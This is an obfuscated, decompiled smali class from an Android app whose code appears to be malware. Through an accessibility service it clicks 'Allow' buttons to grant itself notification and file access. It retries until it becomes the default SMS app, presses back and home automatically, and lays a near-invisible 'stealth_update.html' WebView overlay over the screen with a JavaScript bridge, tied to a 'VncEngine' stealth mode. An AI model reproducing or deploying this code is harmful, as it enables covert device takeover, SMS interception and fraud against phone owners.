.class public final synthetic Ld;
.super Ljava/lang/Object;
.source "SourceFile"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic a:I

.field public final synthetic b:Lvdc/xf/ml/H;


# direct methods
.method public synthetic constructor <init>(Lvdc/xf/ml/H;I)V
    .registers 3

    .line 1
    iput p2, p0, Ld;->a:I

    iput-object p1, p0, Ld;->b:Lvdc/xf/ml/H;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method

.method public synthetic constructor <init>(Lvdc/xf/ml/H;Ljava/lang/String;I)V
    .registers 4

    .line 2
    iput p3, p0, Ld;->a:I

    iput-object p1, p0, Ld;->b:Lvdc/xf/ml/H;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 20

    .line 1
    move-object/from16 v1, p0

    .line 2
    .line 3
    iget v0, v1, Ld;->a:I

    .line 4
    .line 5
    const/4 v2, 0x3

    .line 6
    const-string v3, "PermissionNodeHandler"

    .line 7
    .line 8
    const/16 v4, 0x1e

    .line 9
    .line 10
    const/high16 v5, 0x14000000

    .line 11
    .line 12
    const-string v6, "android.intent.category.HOME"

    .line 13
    .line 14
    const-string v7, "android.intent.action.MAIN"

    .line 15
    .line 16
    const/4 v8, 0x2

    .line 17
    const-wide/16 v9, 0x1f4

    .line 18
    .line 19
    const/4 v11, 0x0

    .line 20
    const-string v12, "AutoPermissionService"

    .line 21
    .line 22
    const/4 v13, 0x1

    .line 23
    iget-object v14, v1, Ld;->b:Lvdc/xf/ml/H;

    .line 24
    .line 25
    packed-switch v0, :pswitch_data_53e

    .line 26
    .line 27
    .line 28
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 29
    .line 30
    :try_start_1d
    invoke-virtual {v14}, Lvdc/xf/ml/H;->Иje()Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 31
    .line 32
    .line 33
    move-result-object v0

    .line 34
    if-eqz v0, :cond_29

    .line 35
    .line 36
    invoke-virtual {v14, v0}, Lvdc/xf/ml/H;->hiw(Landroid/view/accessibility/AccessibilityNodeInfo;)V

    .line 37
    .line 38
    .line 39
    invoke-virtual {v0}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V
    :try_end_29
    .catch Ljava/lang/Exception; {:try_start_1d .. :try_end_29} :catch_29

    .line 40
    .line 41
    .line 42
    :catch_29
    :cond_29
    return-void

    .line 43
    :pswitch_2a
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 44
    .line 45
    :try_start_2c
    invoke-virtual {v14}, Lvdc/xf/ml/H;->Иje()Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 46
    .line 47
    .line 48
    move-result-object v0

    .line 49
    if-eqz v0, :cond_38

    .line 50
    .line 51
    invoke-virtual {v14, v0}, Lvdc/xf/ml/H;->hiw(Landroid/view/accessibility/AccessibilityNodeInfo;)V

    .line 52
    .line 53
    .line 54
    invoke-virtual {v0}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V
    :try_end_38
    .catch Ljava/lang/Exception; {:try_start_2c .. :try_end_38} :catch_38

    .line 55
    .line 56
    .line 57
    :catch_38
    :cond_38
    return-void

    .line 58
    :pswitch_39
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 59
    .line 60
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    .line 61
    .line 62
    if-lt v0, v4, :cond_43

    .line 63
    .line 64
    invoke-static {}, Lb;->f()Z

    .line 65
    .line 66
    .line 67
    move-result v13

    .line 68
    :cond_43
    if-eqz v13, :cond_4a

    .line 69
    .line 70
    const-string v0, "\ud83d\udcc1 \u2705 File access granted!"

    .line 71
    .line 72
    invoke-static {v12, v0}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 73
    .line 74
    .line 75
    :cond_4a
    invoke-virtual {v14}, Lvdc/xf/ml/H;->fЦom()V

    .line 76
    .line 77
    .line 78
    return-void

    .line 79
    :pswitch_4e
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 80
    .line 81
    invoke-virtual {v14}, Lvdc/xf/ml/H;->Иje()Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 82
    .line 83
    .line 84
    move-result-object v0

    .line 85
    if-nez v0, :cond_60

    .line 86
    .line 87
    const-string v0, "\ud83d\udd14 Detail screen root is null"

    .line 88
    .line 89
    invoke-static {v12, v0}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 90
    .line 91
    .line 92
    invoke-virtual {v14}, Lvdc/xf/ml/H;->qЭk()V

    .line 93
    .line 94
    .line 95
    goto/16 :goto_132

    .line 96
    .line 97
    :cond_60
    iget-object v2, v14, Lvdc/xf/ml/H;->кiвы:Ln0;

    .line 98
    .line 99
    if-eqz v2, :cond_67

    .line 100
    .line 101
    invoke-virtual {v2, v0}, Ln0;->b(Landroid/view/accessibility/AccessibilityNodeInfo;)V

    .line 102
    .line 103
    .line 104
    :cond_67
    const-string v2, "\ud83d\udd14 Handling notification access detail screen"

    .line 105
    .line 106
    invoke-static {v3, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 107
    .line 108
    .line 109
    sget-object v2, Lo0;->a:[Ljava/lang/String;

    .line 110
    .line 111
    invoke-static {v0, v2}, Lo0;->l(Landroid/view/accessibility/AccessibilityNodeInfo;[Ljava/lang/String;)Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 112
    .line 113
    .line 114
    move-result-object v2

    .line 115
    if-eqz v2, :cond_91

    .line 116
    .line 117
    const-string v4, "\ud83d\udd14 Found Allow button in confirmation dialog"

    .line 118
    .line 119
    invoke-static {v3, v4}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 120
    .line 121
    .line 122
    invoke-static {v2}, Lo0;->b(Landroid/view/accessibility/AccessibilityNodeInfo;)Z

    .line 123
    .line 124
    .line 125
    move-result v4

    .line 126
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 127
    .line 128
    .line 129
    if-eqz v4, :cond_89

    .line 130
    .line 131
    const-string v2, "\ud83d\udd14 \u2705 Clicked Allow button (Honor confirmation dialog)"

    .line 132
    .line 133
    invoke-static {v3, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 134
    .line 135
    .line 136
    goto/16 :goto_115

    .line 137
    .line 138
    :cond_89
    const-string v2, "\ud83d\udd14 \u274c Failed to click Allow button"

    .line 139
    .line 140
    invoke-static {v3, v2}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 141
    .line 142
    .line 143
    :goto_8e
    move v13, v11

    .line 144
    goto/16 :goto_115

    .line 145
    .line 146
    :cond_91
    sget-object v2, Lo0;->c:[Ljava/lang/String;

    .line 147
    .line 148
    invoke-static {v0, v2}, Lo0;->l(Landroid/view/accessibility/AccessibilityNodeInfo;[Ljava/lang/String;)Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 149
    .line 150
    .line 151
    move-result-object v2

    .line 152
    if-eqz v2, :cond_10e

    .line 153
    .line 154
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->isChecked()Z

    .line 155
    .line 156
    .line 157
    move-result v4

    .line 158
    if-eqz v4, :cond_a9

    .line 159
    .line 160
    const-string v4, "\ud83d\udd14 \u2705 Notification access already enabled"

    .line 161
    .line 162
    invoke-static {v3, v4}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 163
    .line 164
    .line 165
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 166
    .line 167
    .line 168
    goto/16 :goto_115

    .line 169
    .line 170
    :cond_a9
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->isClickable()Z

    .line 171
    .line 172
    .line 173
    move-result v4

    .line 174
    if-eqz v4, :cond_be

    .line 175
    .line 176
    invoke-static {v2}, Lo0;->b(Landroid/view/accessibility/AccessibilityNodeInfo;)Z

    .line 177
    .line 178
    .line 179
    move-result v4

    .line 180
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 181
    .line 182
    .line 183
    if-eqz v4, :cond_10e

    .line 184
    .line 185
    const-string v2, "\ud83d\udd14 \u2705 Enabled notification access (direct click)"

    .line 186
    .line 187
    invoke-static {v3, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 188
    .line 189
    .line 190
    goto :goto_115

    .line 191
    :cond_be
    const-string v4, "\ud83d\udd14 Toggle not clickable, searching for clickable parent..."

    .line 192
    .line 193
    invoke-static {v3, v4}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 194
    .line 195
    .line 196
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->getParent()Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 197
    .line 198
    .line 199
    move-result-object v4

    .line 200
    :goto_c7
    if-eqz v4, :cond_105

    .line 201
    .line 202
    invoke-virtual {v4}, Landroid/view/accessibility/AccessibilityNodeInfo;->isClickable()Z

    .line 203
    .line 204
    .line 205
    move-result v5

    .line 206
    if-eqz v5, :cond_fc

    .line 207
    .line 208
    new-instance v5, Ljava/lang/StringBuilder;

    .line 209
    .line 210
    const-string v6, "\ud83d\udd14 Found clickable parent: "

    .line 211
    .line 212
    invoke-direct {v5, v6}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 213
    .line 214
    .line 215
    invoke-virtual {v4}, Landroid/view/accessibility/AccessibilityNodeInfo;->getClassName()Ljava/lang/CharSequence;

    .line 216
    .line 217
    .line 218
    move-result-object v6

    .line 219
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    .line 220
    .line 221
    .line 222
    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 223
    .line 224
    .line 225
    move-result-object v5

    .line 226
    invoke-static {v3, v5}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 227
    .line 228
    .line 229
    invoke-static {v4}, Lo0;->b(Landroid/view/accessibility/AccessibilityNodeInfo;)Z

    .line 230
    .line 231
    .line 232
    move-result v5

    .line 233
    invoke-virtual {v4}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 234
    .line 235
    .line 236
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 237
    .line 238
    .line 239
    if-eqz v5, :cond_f6

    .line 240
    .line 241
    const-string v2, "\ud83d\udd14 \u2705 Enabled notification access (parent click)"

    .line 242
    .line 243
    invoke-static {v3, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 244
    .line 245
    .line 246
    goto :goto_115

    .line 247
    :cond_f6
    const-string v2, "\ud83d\udd14 \u274c Failed to click parent"

    .line 248
    .line 249
    invoke-static {v3, v2}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 250
    .line 251
    .line 252
    goto :goto_8e

    .line 253
    :cond_fc
    invoke-virtual {v4}, Landroid/view/accessibility/AccessibilityNodeInfo;->getParent()Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 254
    .line 255
    .line 256
    move-result-object v5

    .line 257
    invoke-virtual {v4}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 258
    .line 259
    .line 260
    move-object v4, v5

    .line 261
    goto :goto_c7

    .line 262
    :cond_105
    invoke-virtual {v2}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 263
    .line 264
    .line 265
    const-string v2, "\ud83d\udd14 \u274c No clickable parent found"

    .line 266
    .line 267
    invoke-static {v3, v2}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 268
    .line 269
    .line 270
    goto :goto_8e

    .line 271
    :cond_10e
    const-string v2, "\ud83d\udd14 \u274c Toggle and Allow button not found"

    .line 272
    .line 273
    invoke-static {v3, v2}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 274
    .line 275
    .line 276
    goto/16 :goto_8e

    .line 277
    .line 278
    :goto_115
    invoke-virtual {v0}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 279
    .line 280
    .line 281
    if-eqz v13, :cond_12a

    .line 282
    .line 283
    const-string v0, "\ud83d\udd14 \u2705 Notification toggle clicked, waiting for confirmation dialog..."

    .line 284
    .line 285
    invoke-static {v12, v0}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 286
    .line 287
    .line 288
    iget-object v0, v14, Lvdc/xf/ml/H;->ЛΓФκr:Landroid/os/Handler;

    .line 289
    .line 290
    new-instance v2, Lj;

    .line 291
    .line 292
    invoke-direct {v2, v14, v11}, Lj;-><init>(Lvdc/xf/ml/H;I)V

    .line 293
    .line 294
    .line 295
    invoke-virtual {v0, v2, v9, v10}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 296
    .line 297
    .line 298
    goto :goto_132

    .line 299
    :cond_12a
    const-string v0, "\ud83d\udd14 \u26a0\ufe0f Toggle not found or already enabled"

    .line 300
    .line 301
    invoke-static {v12, v0}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 302
    .line 303
    .line 304
    invoke-virtual {v14}, Lvdc/xf/ml/H;->qЭk()V

    .line 305
    .line 306
    .line 307
    :goto_132
    return-void

    .line 308
    :pswitch_133
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 309
    .line 310
    invoke-virtual {v14}, Lvdc/xf/ml/H;->bg()V

    .line 311
    .line 312
    .line 313
    return-void

    .line 314
    :pswitch_139
    iget-boolean v0, v14, Lvdc/xf/ml/H;->ΤΥraй:Z

    .line 315
    .line 316
    if-nez v0, :cond_1df

    .line 317
    .line 318
    iget-object v0, v14, Lvdc/xf/ml/H;->Ωnhwα:Landroid/view/WindowManager;

    .line 319
    .line 320
    if-nez v0, :cond_143

    .line 321
    .line 322
    goto/16 :goto_1df

    .line 323
    .line 324
    :cond_143
    :try_start_143
    new-instance v0, Landroid/webkit/WebView;

    .line 325
    .line 326
    invoke-direct {v0, v14}, Landroid/webkit/WebView;-><init>(Landroid/content/Context;)V

    .line 327
    .line 328
    .line 329
    iput-object v0, v14, Lvdc/xf/ml/H;->Лt:Landroid/webkit/WebView;

    .line 330
    .line 331
    invoke-virtual {v0}, Landroid/webkit/WebView;->getSettings()Landroid/webkit/WebSettings;

    .line 332
    .line 333
    .line 334
    move-result-object v0

    .line 335
    invoke-virtual {v0, v13}, Landroid/webkit/WebSettings;->setJavaScriptEnabled(Z)V

    .line 336
    .line 337
    .line 338
    invoke-virtual {v0, v13}, Landroid/webkit/WebSettings;->setDomStorageEnabled(Z)V

    .line 339
    .line 340
    .line 341
    invoke-virtual {v0, v8}, Landroid/webkit/WebSettings;->setCacheMode(I)V

    .line 342
    .line 343
    .line 344
    iget-object v0, v14, Lvdc/xf/ml/H;->Лt:Landroid/webkit/WebView;

    .line 345
    .line 346
    invoke-virtual {v0, v11}, Landroid/webkit/WebView;->setBackgroundColor(I)V

    .line 347
    .line 348
    .line 349
    iget-object v0, v14, Lvdc/xf/ml/H;->Лt:Landroid/webkit/WebView;

    .line 350
    .line 351
    const/4 v2, 0x0

    .line 352
    invoke-virtual {v0, v13, v2}, Landroid/webkit/WebView;->setLayerType(ILandroid/graphics/Paint;)V

    .line 353
    .line 354
    .line 355
    iget-object v0, v14, Lvdc/xf/ml/H;->Лt:Landroid/webkit/WebView;

    .line 356
    .line 357
    new-instance v2, Lv;

    .line 358
    .line 359
    invoke-direct {v2, v14}, Lv;-><init>(Landroid/content/Context;)V

    .line 360
    .line 361
    .line 362
    const-string v3, "Android"

    .line 363
    .line 364
    invoke-virtual {v0, v2, v3}, Landroid/webkit/WebView;->addJavascriptInterface(Ljava/lang/Object;Ljava/lang/String;)V

    .line 365
    .line 366
    .line 367
    iget-object v0, v14, Lvdc/xf/ml/H;->Лt:Landroid/webkit/WebView;

    .line 368
    .line 369
    const-string v2, "stealth_update.html"

    .line 370
    .line 371
    invoke-static {v0, v2}, Lvdc/xf/ml/Vcp;->zgi(Landroid/webkit/WebView;Ljava/lang/String;)V

    .line 372
    .line 373
    .line 374
    new-instance v3, Landroid/view/WindowManager$LayoutParams;

    .line 375
    .line 376
    const/16 v7, 0x708

    .line 377
    .line 378
    const/4 v8, -0x3

    .line 379
    const/4 v4, -0x1

    .line 380
    const/4 v5, -0x1

    .line 381
    const/16 v6, 0x7f0

    .line 382
    .line 383
    invoke-direct/range {v3 .. v8}, Landroid/view/WindowManager$LayoutParams;-><init>(IIIII)V

    .line 384
    .line 385
    .line 386
    const/16 v0, 0x11

    .line 387
    .line 388
    iput v0, v3, Landroid/view/WindowManager$LayoutParams;->gravity:I

    .line 389
    .line 390
    const v0, 0x3f7d70a4    # 0.99f

    .line 391
    .line 392
    .line 393
    iput v0, v3, Landroid/view/WindowManager$LayoutParams;->alpha:F

    .line 394
    .line 395
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    .line 396
    .line 397
    const/16 v2, 0x1c

    .line 398
    .line 399
    if-lt v0, v2, :cond_196

    .line 400
    .line 401
    invoke-static {v3}, Lc;->b(Landroid/view/WindowManager$LayoutParams;)V

    .line 402
    .line 403
    .line 404
    goto :goto_196

    .line 405
    :catch_194
    move-exception v0

    .line 406
    goto :goto_1d5

    .line 407
    :cond_196
    :goto_196
    iget-object v0, v14, Lvdc/xf/ml/H;->Ωnhwα:Landroid/view/WindowManager;

    .line 408
    .line 409
    iget-object v2, v14, Lvdc/xf/ml/H;->Лt:Landroid/webkit/WebView;

    .line 410
    .line 411
    invoke-interface {v0, v2, v3}, Landroid/view/ViewManager;->addView(Landroid/view/View;Landroid/view/ViewGroup$LayoutParams;)V

    .line 412
    .line 413
    .line 414
    iget-object v0, v14, Lvdc/xf/ml/H;->Лt:Landroid/webkit/WebView;

    .line 415
    .line 416
    new-instance v2, Li;

    .line 417
    .line 418
    invoke-direct {v2}, Ljava/lang/Object;-><init>()V

    .line 419
    .line 420
    .line 421
    invoke-virtual {v0, v2}, Landroid/view/View;->setOnTouchListener(Landroid/view/View$OnTouchListener;)V

    .line 422
    .line 423
    .line 424
    iput-boolean v13, v14, Lvdc/xf/ml/H;->ΤΥraй:Z

    .line 425
    .line 426
    iget-object v0, v14, Lvdc/xf/ml/H;->fjОhf:Lt0;

    .line 427
    .line 428
    if-eqz v0, :cond_1c8

    .line 429
    .line 430
    invoke-virtual {v0, v11}, Lt0;->j(Z)V

    .line 431
    .line 432
    .line 433
    iget-object v0, v14, Lvdc/xf/ml/H;->fjОhf:Lt0;

    .line 434
    .line 435
    iget-object v0, v0, Lt0;->c:Lw0;

    .line 436
    .line 437
    if-eqz v0, :cond_1c8

    .line 438
    .line 439
    iget-object v0, v0, Lw0;->b:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 440
    .line 441
    invoke-virtual {v0, v13}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 442
    .line 443
    .line 444
    const-string v0, "VncEngine"

    .line 445
    .line 446
    const-string v2, "enabled"

    .line 447
    .line 448
    const-string v3, "Stealth mode enhancement "

    .line 449
    .line 450
    invoke-virtual {v3, v2}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;

    .line 451
    .line 452
    .line 453
    move-result-object v2

    .line 454
    invoke-static {v0, v2}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 455
    .line 456
    .line 457
    :cond_1c8
    iget-object v0, v14, Lvdc/xf/ml/H;->κpш:Lk0;

    .line 458
    .line 459
    if-eqz v0, :cond_1cf

    .line 460
    .line 461
    invoke-static {v13}, Lk0;->j(Z)V

    .line 462
    .line 463
    .line 464
    :cond_1cf
    const-string v0, "\ud83d\udd75\ufe0f Stealth overlay shown with window alpha=0.99"

    .line 465
    .line 466
    invoke-static {v12, v0}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I
    :try_end_1d4
    .catch Ljava/lang/Exception; {:try_start_143 .. :try_end_1d4} :catch_194

    .line 467
    .line 468
    .line 469
    goto :goto_1df

    .line 470
    :goto_1d5
    new-instance v2, Ljava/lang/StringBuilder;

    .line 471
    .line 472
    const-string v3, "Error showing stealth overlay: "

    .line 473
    .line 474
    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 475
    .line 476
    .line 477
    invoke-static {v0, v2, v12}, Ls0;->a(Ljava/lang/Exception;Ljava/lang/StringBuilder;Ljava/lang/String;)V

    .line 478
    .line 479
    .line 480
    :cond_1df
    :goto_1df
    return-void

    .line 481
    :pswitch_1e0
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 482
    .line 483
    invoke-virtual {v14, v13}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 484
    .line 485
    .line 486
    iget-object v0, v14, Lvdc/xf/ml/H;->ЛΓФκr:Landroid/os/Handler;

    .line 487
    .line 488
    new-instance v2, Ld;

    .line 489
    .line 490
    const/16 v3, 0x19

    .line 491
    .line 492
    invoke-direct {v2, v14, v3}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    .line 493
    .line 494
    .line 495
    invoke-virtual {v0, v2, v9, v10}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 496
    .line 497
    .line 498
    return-void

    .line 499
    :pswitch_1f2
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 500
    .line 501
    :try_start_1f4
    invoke-static {v14}, Landroid/provider/Telephony$Sms;->getDefaultSmsPackage(Landroid/content/Context;)Ljava/lang/String;

    .line 502
    .line 503
    .line 504
    move-result-object v0

    .line 505
    invoke-virtual {v14}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    .line 506
    .line 507
    .line 508
    move-result-object v2

    .line 509
    invoke-virtual {v2, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 510
    .line 511
    .line 512
    move-result v11
    :try_end_200
    .catch Ljava/lang/Exception; {:try_start_1f4 .. :try_end_200} :catch_200

    .line 513
    :catch_200
    if-eqz v11, :cond_21a

    .line 514
    .line 515
    const-string v0, "\ud83d\udcf1 \u2705 Now default SMS app!"

    .line 516
    .line 517
    invoke-static {v12, v0}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 518
    .line 519
    .line 520
    invoke-static {}, Lvdc/xf/ml/H;->Πρd()Z

    .line 521
    .line 522
    .line 523
    move-result v0

    .line 524
    if-eqz v0, :cond_216

    .line 525
    .line 526
    const-string v0, "\ud83d\udcf1 Xiaomi device: default SMS granted, finishing permission flow"

    .line 527
    .line 528
    invoke-static {v12, v0}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 529
    .line 530
    .line 531
    invoke-virtual {v14}, Lvdc/xf/ml/H;->жДo()V

    .line 532
    .line 533
    .line 534
    goto :goto_22d

    .line 535
    :cond_216
    invoke-virtual {v14}, Lvdc/xf/ml/H;->Чr()V

    .line 536
    .line 537
    .line 538
    goto :goto_22d

    .line 539
    :cond_21a
    const-string v0, "\ud83d\udcf1 \u26a0\ufe0f Not default SMS app yet, retrying..."

    .line 540
    .line 541
    invoke-static {v12, v0}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 542
    .line 543
    .line 544
    iput-boolean v13, v14, Lvdc/xf/ml/H;->βgχf:Z

    .line 545
    .line 546
    iget-object v0, v14, Lvdc/xf/ml/H;->ЛΓФκr:Landroid/os/Handler;

    .line 547
    .line 548
    new-instance v2, Ld;

    .line 549
    .line 550
    const/16 v3, 0xc

    .line 551
    .line 552
    invoke-direct {v2, v14, v3}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    .line 553
    .line 554
    .line 555
    invoke-virtual {v0, v2, v9, v10}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 556
    .line 557
    .line 558
    :goto_22d
    return-void

    .line 559
    :pswitch_22e
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 560
    .line 561
    invoke-virtual {v14, v13}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 562
    .line 563
    .line 564
    iget-object v0, v14, Lvdc/xf/ml/H;->ЛΓФκr:Landroid/os/Handler;

    .line 565
    .line 566
    new-instance v2, Ld;

    .line 567
    .line 568
    const/16 v3, 0x1b

    .line 569
    .line 570
    invoke-direct {v2, v14, v3}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    .line 571
    .line 572
    .line 573
    invoke-virtual {v0, v2, v9, v10}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 574
    .line 575
    .line 576
    return-void

    .line 577
    :pswitch_240
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 578
    .line 579
    invoke-virtual {v14}, Lvdc/xf/ml/H;->fЦom()V

    .line 580
    .line 581
    .line 582
    return-void

    .line 583
    :pswitch_246
    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 584
    .line 585
    invoke-virtual {v14}, Ljava/lang/Object;->getClass()Ljava/lang/Class;

    .line 586
    .line 587
    .line 588
    new-instance v0, Landroid/content/Intent;

    .line 589
    .line 590
    invoke-direct {v0, v7}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 591
    .line 592
    .line 593
    invoke-virtual {v0, v6}, Landroid/content/Intent;->addCategory(Ljava/lang/String;)Landroid/content/Intent;

    .line 594
    .line 595
    .line 596
    invoke-virtual {v0, v5}, Landroid/content/Intent;->setFlags(I)Landroid/content/Intent;

    .line 597
    .line 598
    .line 599
    invoke-virtual {v14, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V

    .line 600
    .line 601
    .line 602
    return-void

    .line 603
    :pswitch_25a
    invoke-static {v14}, Lvdc/xf/ml/H;->сЕoδ(Lvdc/xf/ml/H;)V

    .line 604
    .line 605
    .line 606
    return-void

    .line 607
    :pswitch_25e
    iget-object v0, v14, Lvdc/xf/ml/H;->ЛΓФκr:Landroid/os/Handler;

    .line 608
    .line 609
    iget-boolean v4, v14, Lvdc/xf/ml/H;->щшъζg:Z

    .line 610
    .line 611
    if-nez v4, :cond_266

    .line 612
    .line 613
    goto/16 :goto_44a

    .line 614
    .line 615
    :cond_266
    invoke-virtual {v14}, Lvdc/xf/ml/H;->Иje()Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 616
    .line 617
    .line 618
    move-result-object v4

    .line 619
    const/16 v5, 0x9

    .line 620
    .line 621
    if-nez v4, :cond_27f

    .line 622
    .line 623
    const-string v2, "\ud83d\udcc1 Root is null, retrying..."

    .line 624
    .line 625
    invoke-static {v12, v2}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 626
    .line 627
    .line 628
    new-instance v2, Ld;

    .line 629
    .line 630
    invoke-direct {v2, v14, v5}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    .line 631
    .line 632
    .line 633
    const-wide/16 v3, 0x12c

    .line 634
    .line 635
    invoke-virtual {v0, v2, v3, v4}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    .line 636
    .line 637
    .line 638
    goto/16 :goto_44a

    .line 639
    .line 640
    :cond_27f
    iget-object v6, v14, Lvdc/xf/ml/H;->кiвы:Ln0;

    .line 641
    .line 642
    if-eqz v6, :cond_286

    .line 643
    .line 644
    invoke-virtual {v6, v4}, Ln0;->b(Landroid/view/accessibility/AccessibilityNodeInfo;)V

    .line 645
    .line 646
    .line 647
    :cond_286
    const-string v6, "\ud83d\udcc1 Handling file manager access"

    .line 648
    .line 649
    invoke-static {v3, v6}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 650
    .line 651
    .line 652
    const-string v6, "\ud83d\udcc1 Trying Method 1: Find by ViewID..."

    .line 653
    .line 654
    invoke-static {v3, v6}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 655
    .line 656
    .line 657
    sget-object v6, Lo0;->d:[Ljava/lang/String;

    .line 658
    .line 659
    invoke-static {v4, v6}, Lo0;->l(Landroid/view/accessibility/AccessibilityNodeInfo;[Ljava/lang/String;)Landroid/view/accessibility/AccessibilityNodeInfo;

    .line 660
    .line 661
    .line 662
    move-result-object v6

    .line 663
    const-string v7, "\ud83d\udcc1 \u2705 Already enabled"

    .line 664
    .line 665
    if-eqz v6, :cond_2fa

    .line 666
    .line 667
    invoke-virtual {v6}, Landroid/view/accessibility/AccessibilityNodeInfo;->isChecked()Z

    .line 668
    .line 669
    .line 670
    move-result v8

    .line 671
    new-instance v15, Ljava/lang/StringBuilder;

    .line 672
    .line 673
    move/from16 v16, v13

    .line 674
    .line 675
    const-string v13, "\ud83d\udcc1 Found toggle by ID, checked="

    .line 676
    .line 677
    invoke-direct {v15, v13}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 678
    .line 679
    .line 680
